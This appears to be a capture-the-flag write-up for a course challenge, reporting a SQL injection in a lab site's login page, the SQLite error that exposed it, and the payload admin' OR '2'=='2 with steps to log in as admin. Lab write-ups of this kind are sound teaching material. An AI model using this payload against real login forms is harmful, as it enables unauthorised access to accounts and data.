# **Challenge – I will take care of this site**

## **Vulnerability**

**SQL Injection leading to Authentication Bypass.**
User input is directly concatenated into an SQL query without proper sanitization, allowing an attacker to manipulate the query logic and bypass login controls.

## **Where**

The vulnerability is present in the **login page** at:

```
http://ssof2526.challenges.cwte.me:25261
```

Both the **username** and **password** fields are injectable.

## **Discovery**

Injecting a single quote (`'`) into the input fields triggered the following database error:

```
(sqlite3.OperationalError) unrecognized token: "265fda17a34611b1533d8a281ff680dc5791b0ce0a11c25b35e11c8e75685509" [SQL: SELECT id, username, password, bio, age, jackpot_val FROM user WHERE username = ''' AND password = '265fda17a34611b1533d8a281ff680dc5791b0ce0a11c25b35e11c8e75685509'] (Background on this error at: https://sqlalche.me/e/14/e3q8)
```

## **Impact**

An attacker can:

* Bypass authentication entirely.
* Log in as the **admin**.
* Access **restricted sensitive information**.

## **Exploit**

### **Payload Used**

**Username:**

```
admin' OR '2'=='2
```

**Password:**

```
a
```

This transforms the SQL condition into one that always evaluates to **TRUE**, allowing successful login without a valid password.

## **Steps to Reproduce**

1. Open:

   ```
   http://ssof2526.challenges.cwte.me:25261
   ```
2. Enter the payload in the **username** field.
3. Enter any value as the **password**.
4. Submit the form.
5. You are authenticated as **admin**.